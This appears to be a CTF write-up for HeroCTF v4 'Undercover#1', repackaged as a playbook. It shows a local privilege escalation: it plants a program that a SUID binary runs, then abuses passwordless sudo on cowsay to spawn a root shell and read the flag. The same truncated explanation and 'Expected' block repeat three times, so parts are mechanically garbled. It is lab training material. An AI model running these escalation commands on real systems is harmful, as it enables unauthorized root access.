# Undercover#1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1011901A9B23F229`
> Repository: HeroCTF/HeroCTF_v4
> Original path: System/undercover1/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/System/undercover1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** HeroCTF V 4
**Difficulty:** 

## Description

You have been recruited by the CEO of Hero & Co. to test their security. But before handing you out the assignement, the asked you have to prove yourself, and escalate your privileges on this test system all the way to root. The base credentials are: Format : <REDACTED_FLAG> Author : Log_s

## Concept

You have been recruited by the CEO of Hero & Co. to test their security. But before handing you out the assignement, the asked you have to prove yourself, and escalate your privileges on this test system all the way to root. The base credentials are: Format : <REDACTED_FLAG> Author : Log_s

## Objective

Reproduce the documented solution for Undercover#1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write up
- Write up (command 2)
- Write up (command 3)

## Phases

### analysis: Write up

As the flag suggest, this is a very basic privilege escalation exercise. First, user1 is allowed to run the hmmm binary which is owned by user2, and has the SUID bit set. If we run it, we see the ruid is set to uid, and it runs and inexisting WTFFFFF program. Let's create that program. Here we go ! Next up, let's see which sudo rights user2 has. user2 is allowed to run the very usefull utilitary program cowsay as root, without password. https://gtfobins.github.io/ states Let's run this by replac

Documented artifact:
user1@30b4cc252fc8:~$ ./hmmm 
Not sure why, but I'm gonna set my ruid to my uid.
Not sure why, but I'm gonna run the 'WTFFFFF' program right now.
sh: 1: ./WTFFFFF: not found

**Expected:** user1@3d3311eb9fad:~$ ls -l hmmm 
-rwsrwsr-x 1 user2 user2 915136 May  8 21:48 hmmm
...
user2@30b4cc252fc8:~$ TF=$(mktemp)
user2@30b4cc252fc8:~$ echo 'exec "/bin/sh";' >$TF
user2@30b4cc252fc8:~$ sudo $(which cowsay) -f $TF x
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/flag.txt	
<REDACTED_FLAG>

### analysis: Write up (command 2)

As the flag suggest, this is a very basic privilege escalation exercise. First, user1 is allowed to run the hmmm binary which is owned by user2, and has the SUID bit set. If we run it, we see the ruid is set to uid, and it runs and inexisting WTFFFFF program. Let's create that program. Here we go ! Next up, let's see which sudo rights user2 has. user2 is allowed to run the very usefull utilitary program cowsay as root, without password. https://gtfobins.github.io/ states Let's run this by replac

Documented artifact:
user1@30b4cc252fc8:~$ echo "/bin/bash" > WTFFFFF && chmod +x WTFFFFF
user1@30b4cc252fc8:~$ ./hmmm 
Not sure why, but I'm gonna set my ruid to my uid.
Not sure why, but I'm gonna run the 'WTFFFFF' program right now.
user2@30b4cc252fc8:~$ whoami
user2

**Expected:** user1@3d3311eb9fad:~$ ls -l hmmm 
-rwsrwsr-x 1 user2 user2 915136 May  8 21:48 hmmm
...
user2@30b4cc252fc8:~$ TF=$(mktemp)
user2@30b4cc252fc8:~$ echo 'exec "/bin/sh";' >$TF
user2@30b4cc252fc8:~$ sudo $(which cowsay) -f $TF x
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/flag.txt	
<REDACTED_FLAG>

### analysis: Write up (command 3)

As the flag suggest, this is a very basic privilege escalation exercise. First, user1 is allowed to run the hmmm binary which is owned by user2, and has the SUID bit set. If we run it, we see the ruid is set to uid, and it runs and inexisting WTFFFFF program. Let's create that program. Here we go ! Next up, let's see which sudo rights user2 has. user2 is allowed to run the very usefull utilitary program cowsay as root, without password. https://gtfobins.github.io/ states Let's run this by replac

Documented artifact:
user2@30b4cc252fc8:~$ sudo -l
Matching Defaults entries for user2 on 30b4cc252fc8:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User user2 may run the following commands on 30b4cc252fc8:
    (root) NOPASSWD: /usr/games/cowsay

**Expected:** user1@3d3311eb9fad:~$ ls -l hmmm 
-rwsrwsr-x 1 user2 user2 915136 May  8 21:48 hmmm
...
user2@30b4cc252fc8:~$ TF=$(mktemp)
user2@30b4cc252fc8:~$ echo 'exec "/bin/sh";' >$TF
user2@30b4cc252fc8:~$ sudo $(which cowsay) -f $TF x
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/flag.txt	
<REDACTED_FLAG>

## Source

- Repository: `HeroCTF/HeroCTF_v4`
- Path: `System/undercover1/README.md`
- Commit: `33057ed37e9c119c4ac9f949c9c14c451e46af4c`
- URL: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/System/undercover1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
